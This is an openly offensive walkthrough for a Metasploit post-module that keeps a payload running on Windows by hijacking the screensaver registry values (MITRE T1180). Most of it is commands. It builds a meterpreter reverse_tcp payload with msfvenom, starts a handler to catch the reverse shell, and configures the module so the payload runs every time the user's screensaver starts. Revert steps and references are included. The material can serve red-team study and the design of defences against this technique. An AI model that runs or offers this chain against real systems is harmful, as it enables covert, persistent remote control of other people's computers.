<br />

**Exploit Title:** [SCRNSAVE_T1180_persistence.rb](https://github.com/r00t-3xp10it/msf-auxiliarys/blob/master/windows/hijack/SCRNSAVE_T1180_persistence.rb)<br />
**Framework:** Metasploit post-module User-Land Persistence<br />
**Affected systems:** Windows ( 2008 | xp | vista | 7 | 9 | 10 )<br />

<br />

#### DESCRIPTION
To achieve persistence the attacker can modify SCRNSAVE.EXE value in the registry and change its data to point to any malicious file, next the attacker has to enable the screensaver on the endpoint and change screensaver timeout by modifying the registry data for 'ScreenSaveActive' and 'ScreenSaveTimeOut'. Once this is completed, anytime the user leaves their desktop unattended for the specified amount of time, the screensaver function automatically kicks in and executes the attackers malicious PE/Appl.

<br /><br /><br /><br />

#### STEP-BY-STEP (execute commands in terminal)

- download metasploit post-module

      wget https://raw.githubusercontent.com/r00t-3xp10it/msf-auxiliarys/master/windows/hijack/SCRNSAVE_T1180_persistence.rb

<br />
  
- copy module to metasploit database

      path=$(locate modules/post/windows/escalate | grep -v '\doc' | grep -v '\documentation' | head -n 1)
      sudo cp SCRNSAVE_T1180_persistence.rb $path/SCRNSAVE_T1180_persistence.rb

<br />
  
- start postgresql

      sudo service postgresql start

<br />

- rebuild msfdb database

      sudo msfdb reinit

**WARNING: Do not enter username and password if asked** (msfdb will use default creds)

<br />
  
- reload SCRNSAVE_T1180_persistence into msfdb

      sudo msfconsole -x 'db_status;reload_all;exit -y'

<br />
   
- Build payload to test post-module (remmenber to input your ip adrress into LHOST=)

      sudo msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.168.1.11 LPORT=666 -f exe -o binary.exe

<br />

- start multi-handler to recive the connection (remmenber to input your ip adrress into LHOST=)

      sudo msfconsole -q -x 'use exploit/multi/handler; set payload windows/meterpreter/reverse_tcp; set LHOST 192.168.1.11; set LPORT 666; exploit'

<br />
  
- copy binary.exe to target windows machine.. and execute it..<br />

      Im going to copy mine to: C:\Users\pedro\Desktop\binary.exe

<br /><br /><br /><br />

#### TESTING POST-MODULE

#### WARNING: We need to use allways double 'backslash' when setting windows paths.

      Example: set APPL_PATH C:\\Users\\pedro\\Desktop\\binary.exe

<br />
  
- load post-module and config it

      meterpreter > background
      msf5 exploit(multi/handler) > search T1180
      msf5 exploit(multi/handler) > use post/windows/escalate/SCRNSAVE_T1180_persistence
      msf5 post(windows/escalate/SCRNSAVE_T1180_persistence) > info
      msf5 post(windows/escalate/SCRNSAVE_T1180_persistence) > show advanced
      msf5 post(windows/escalate/SCRNSAVE_T1180_persistence) > set LOOT_FOLDER /root
      msf5 post(windows/escalate/SCRNSAVE_T1180_persistence) > set APPL_PATH C:\\Users\\pedro\\Desktop\\binary.exe
      msf5 post(windows/escalate/SCRNSAVE_T1180_persistence) > set LOG_OFF true
      msf5 post(windows/escalate/SCRNSAVE_T1180_persistence) > show advanced options
      msf5 post(windows/escalate/SCRNSAVE_T1180_persistence) > exploit
  
  
<br />

#### WARNING: Target system needs to reboot for the changes take effect ..

      My module should logoff target system, at that time we will lost our meterpreter session.

<br />

- run multi-handler again to recive the connection, when target system logon again.

      msf5 post(windows/escalate/SCRNSAVE_T1180_persistence) > use exploit/multi/handler
      msf5 exploit(multi/handler) > exploit

<br />

#### logon into target machine and wait 10 sec for screensave to trigger binary.exe

    "My module should have 'persisted' binary.exe into screensave application".
    That will execute the binary.exe everytime target user leaves their desktop unattended
    for the specified amount of time (10 sec aprox) the screensaver function automatically
    kicks in and executes our binary.exe (proving that this technic can persiste payloads).

<br />

- to revert target registry to default values ..

      meterpreter > resourse /root/revert_jDfto.rc

<br />

#### WARNING: the target needs to reboot system for changes take effect ..

    The created revert.rc script will not logoff/restart target machine.

<br />

#### FINAL NOTES:

      Since we are 'replacing' the target system 'default' screensaver image (.src)
      That means that everytime our payload gets executed, the screen will be black,
      because the screensave application runs our binary.exe insted of screen-pic.src

      "Execute in a meterpreter prompt [ meterpreter > exit ] to exit 'black' wallpaper"


<br /><br /><br /><br />

#### Module working
![pic](http://i68.tinypic.com/11mcfhw.png)

#### revert target registry to default values before the hack

![pic](http://i68.tinypic.com/2dtoyz9.jpg)

#### mitre ATT&CK T1180 video tutorial
https://www.youtube.com/watch?v=35Yq7ae6F8E&feature=share

<br /><br /><br /><br />

## Referencies

- [https://attack.mitre.org/techniques/T1180](https://attack.mitre.org/techniques/T1180/)
- [https://github.com/r00t-3xp10it/msf-auxiliarys](https://github.com/r00t-3xp10it/msf-auxiliarys)
- [https://ired.team/offensive-security/t1180-screensaver-hijack](https://ired.team/offensive-security/t1180-screensaver-hijack)
- [https://www.howtogeek.com/225305/how-to-find-and-set-screen-savers-on-windows-10](https://www.howtogeek.com/225305/how-to-find-and-set-screen-savers-on-windows-10/)
- [Report module bugs/issues here](https://github.com/r00t-3xp10it/msf-auxiliarys/issues)

<br />

## Special Thanks:

- To my geek wife 'shanty damayanti' (testing/debugging module)

<br />

## Suspicious-Shell-Activity redteam @2019